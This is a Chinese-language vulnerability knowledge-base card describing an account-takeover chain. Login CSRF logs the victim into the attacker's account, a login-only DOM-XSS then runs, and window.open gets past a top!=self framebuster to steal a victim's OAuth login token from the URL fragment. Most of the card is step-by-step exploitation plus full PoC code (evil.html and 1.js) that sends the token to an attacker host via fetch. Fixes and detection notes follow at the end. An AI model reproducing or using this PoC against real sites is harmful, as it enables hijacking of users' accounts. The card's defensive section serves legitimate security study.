---
id: web-generic-oauth-login-csrf-dom-xss-fragment-token-ato
title: 组合链：登录 CSRF 把受害者登进攻击者账号触发仅登录后可用的 DOM-XSS，window.open 绕过 top!=self 打开 OAuth 弹窗，同源读 location.href 窃取 fragment 中的登录 token 接管账号
type: scenario
domain: web
path: web/generic/oauth
technique: login-csrf-dom-xss-popup-fragment-token-ato
tags:
- oauth
- login-csrf
- dom-xss
- token-theft
- account-takeover
- fragment
- window-open
- framebuster-bypass
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-19'
updated: '2026-12-19'
verification:
  verified_by: V1390
  verified_at: '2026-12-19T18:10:16+08:00'
  notes: '已对照原文与截图核对：evil.html（iframe 用攻击者未使用 token 登录 + 6 秒后跳 XSS URL）、1.js（window.open QQ OAuth，redirect_uri 指 B 站回调且 s_url=.../#/Login、fwd_flag=7、9 秒后读 myWindow.document.location.href 并 fetch 外带）、top!=self 防嵌套代码与 window.open 绕过、s_url 尾部 # 使 token 落 fragment、重放 token 接管均与原文及截图 01/02/05/11/12 一致；无来源URL/文章ID/社区名泄漏（graph.qq.com 为公开 OAuth 端点）。原文无受影响版本，未设 affected_versions。dedup 复查：related 为 self-XSS 经 OAuth 登录 CSRF 放大等其它链，机制/PoC 不同，非同链；本条为同批 3 张原子卡的组合链，保留。'
url: /docs/web/generic/oauth/web-generic-oauth-login-csrf-dom-xss-fragment-token-ato/
draft: false
kb_aliases:
- Login CSRF + DOM-XSS + unsafe URL redirect
- 组合漏洞账号劫持
- window.open 绕过防嵌套
- popup 同源读 location.href
- OAuth 登录 token 窃取
- 登录 CSRF 放大 XSS
---

# 一句话结论

攻击者把三处缺陷串成账号接管：用登录 CSRF（`GET /Index/Login?token=<攻击者未使用 token>` 不校验 Referer）把受害者登进攻击者账号，从而触发「仅登录后可触发」的 DOM-XSS；XSS 用 `window.open` 打开第三方 OAuth 登录弹窗（绕过中转站 `top != self` 的防嵌套跳转），并利用回跳参数 `s_url` 尾部追加 `#` 让受害者新签发的登录 token 落在 URL fragment 中；弹窗最终与 XSS 页同源，XSS 直接读 `myWindow.document.location.href` 外带 token，攻击者用该 token 登录受害者账号。

# 原理

- **登录 CSRF 让「登录后才可触发的 XSS」变成可打任意用户**：登录端点 `GET /Index/Login?token=` 不校验 Referer，且未使用 token 即可登录。攻击者把自有的未使用 token 放入攻击页 iframe，受害者访问后会话变成攻击者账号，于是进入只有登录后才会渲染的 `renderFrame` 页面，DOM-XSS 得以触发（XSS 本身见关联卡）。
- **DOM-XSS 提供脚本执行**：`renderFrame` 把 URL 可控内容拼进 `$('<iframe src="' + url + '">')`，`"/onload=...` 逃逸属性注入事件处理器，XSS 在 A 站源内执行攻击者的 JS。
- **`s_url` 尾部 `#` 绕过把 token 送进 fragment**：中转站回调校验 `s_url` 后 302 到 `https://<A>/Index/Login#?token=<受害者 token>`——`#` 之后不发给服务器，A 站服务端拿不到 token 所以登录失败（token 不被消耗、留在登录页 URL 里），但完整的 `location.href` 含 token。
- **`window.open` 绕过 `top != self` 防嵌套**：中转站页面用 `if (top != self) { top.location.href = s_url; } else { top.location.replace(s_url); }` 阻止被 iframe 嵌入。攻击者改用 `window.open` 打开一个新弹窗：弹窗是顶层窗口（`top == self`），防嵌套逻辑不跳走，OAuth 登录正常进行。
- **同源读取弹窗 URL**：弹窗最终落到 A 站的 `Login` 页（与 XSS 页面同源，都是 A 站），XSS 脚本可跨窗口读 `myWindow.document.location.href`（若在跨域 iframe 里则受同源策略限制读不到）。
- **最后一步**：攻击者拿到受害者 token 后正常访问 `https://<A>/Index/Login?token=<受害者 token>`，即可登录受害者账号完成接管。

# 触发条件

- 目标站使用第三方（如 QQ）OAuth 登录，并经中转站（B 站）以 `s_url` 参数回跳 A 站，回跳 URL 末尾拼接一次性 token（`?token=`）。
- A 站登录端点 `GET /Index/Login?token=` 不校验 Referer、未使用 token 即可登录（Login CSRF），且 token 不绑定发起会话。
- A 站存在仅登录后触发的 DOM-XSS（如 renderFrame 属性逃逸）。
- 中转站 `s_url` 校验允许尾部追加 `%23`（`#`）。
- 中转站有 `top != self` 型 JS 防嵌套；受害者浏览器允许弹窗。
- 受害者会被诱导访问攻击页面，且愿意/能够在弹窗中用第三方账号登录。

# 利用步骤

1. 攻击者登录自己的账号，在登录回调中抓到一个未使用的 token（不要用掉）。
2. 在攻击者站点放置 `evil.html`：一个 iframe 指向 `https://<A>/Index/Login?token=<My_token>`（登录 CSRF 把受害者登进攻击者账号），并 `setTimeout` 数秒后把顶层窗口跳到 XSS URL `https://<A>/xxx/%22/onload=%20eval(atob("BASE64_1JS"))//`（触发 DOM-XSS 执行 1.js）。
3. `1.js` 在 A 站源内运行：`window.open` 打开 QQ OAuth 授权页，`redirect_uri` 指向中转站回调并把 `s_url` 设为 `https://<A>/Index/Login#/Login`（`%23` 编码），`fwd_flag=7`。
4. 受害者在弹窗里用自己的 QQ 账号登录 → 中转站签发新 token 并 302 到 `https://<A>/Index/Login#?token=<受害者 token>` → A 站服务端收到的请求不含 token，登录失败停在 Login 页，token 留在 URL fragment。
5. `1.js` 等待约 9 秒（等 OAuth 流程完成）后读取 `myWindow.document.location.href`（同源可读），`fetch` 外带到攻击者服务器。
6. 攻击者用受害者 token 访问 `https://<A>/Index/Login?token=<受害者 token>` 登录受害者账号，完成账号接管。

# PoC

`evil.html`：

```html
<!DOCTYPE html>
<html>
<head><meta charset="UTF-8"><title>Login CSRF</title></head>
<body>
<!-- 用攻击者的 token 把受害者登录进攻击者账号 -->
<iframe src="https://<A>/Index/Login?token={My_token}"
        sandbox="allow-popups allow-scripts allow-same-origin"
        width="500px" height="500px"></iframe>
<script>
  function redirect2xss() {
    // DOM-XSS：%22 为双引号，onload 内 eval base64 脚本
    window.location.href = "https://<A>/xxx/%22/onload=%20eval(atob(\"BASE64_1JS\"))//";
  }
  setTimeout(redirect2xss, 6000);
</script>
</body>
</html>
```

`1.js`（经 XSS 加载，在 A 站源内执行）：

```js
document.body.onload = function () {
  // window.open 弹出顶层窗口，绕过 top != self 防嵌套
  myWindow = window.open(
    'https://graph.qq.com/oauth2.0/show?which=Login&display=pc&client_id=<CLIENT_ID>&response_type=code' +
    '&redirect_uri=' + encodeURIComponent('https://<B>/login/qqAccessCallback?s_url=' +
      encodeURIComponent('https://<A>/Index/Login#/Login') + '&fwd_flag=7') +
    '&state=aaa', '', 'width=600,height=600');
  setTimeout(function () {
    // 弹窗与 XSS 页同为 A 站源，可读 location.href（含 # 后的 token）
    data = myWindow.document.location.href;
    fetch("//<attacker>/?data=" + escape(data));
  }, 9000);
};
```

`BASE64_1JS` 为上述 `1.js` 的 base64；原文 payload 里 `eval(atob(...))` 解码出的就是一个向 body 追加 `<script src="https://<attacker>/1.js">` 的脚本加载器。

# 变体与关联

- 变体：若 XSS 无需登录即可触发，可省去登录 CSRF；登录 CSRF 的作用是把「仅登录后可用」的 XSS 变成可打匿名受害者。
- 变体：不用 `window.open` 而用 iframe 时，中转站的 `top != self` 会把顶层页跳走且跨域 iframe 无法读 `location.href`；用 `window.open` 得到顶层且同源的弹窗是关键。
- 变体：回跳参数尾部可用 `%23` 之外其它被校验放行的字符来影响拼接；token 也可通过添加 `#` 让它经其它同源脚本读取（如 `location.hash` 类 sink）。
- 关联：[[web-generic-csrf-login-token-get-url-referer-unchecked-iframe]]（登录 CSRF 原语）、[[web-generic-xss-jquery-iframe-html-string-attr-breakout-dom-xss]]（DOM-XSS gadget）、[[web-generic-oauth-redirect-param-trailing-hash-fragment-token]]（s_url 尾部 `#` 绕过）、[[web-generic-xss-self-xss-oauth-login-csrf-iframe-sso-escalation]]（另一条 login CSRF 放大 self-XSS 的链）、[[web-generic-oauth-referer-callback-host-token-leak-login-csrf-ato]]（登录 CSRF + OAuth token 泄露的另一路线）。
- 边界：登录端点校验 Referer/Origin 且 token 绑定会话时登录 CSRF 失效；`s_url` 校验拒绝尾随 `#` 时 token 正常被服务端消费在 query 中、登录成功且不留在 URL；防嵌套改用 `X-Frame-Options`/CSP `frame-ancestors` 只挡 iframe，不挡 `window.open` 弹窗；弹窗被拦截或无同源读取条件时无法取 token。

# 检测与防御

- 修复：登录端点校验 Referer/Origin，token 与发起登录的会话绑定且一次性；登录改 POST + CSRF token（断登录 CSRF）。
- 修复：修复 `renderFrame` 的 HTML 字符串拼接（见关联 XSS 卡）。
- 修复：`s_url` 回跳参数按解析后的 scheme+host+path 精确匹配，拒绝 fragment/尾部多余字符；token 一次性且消费后作废。
- 修复：防嵌套用 `X-Frame-Options: DENY` 或 CSP `frame-ancestors 'none'`，不要只靠 JS `top != self`。
- 检测：登录请求 Referer 异常（站外）；`s_url` 含 `%23`/`#`、Location 含 `#?token=`；同一 IP/UA 在短时间内用两套身份登录；页面出现外连 `?data=` 并携带 `token=` 的请求；弹窗跨窗口读取 `location.href` 的异常行为可由前端监控记录。
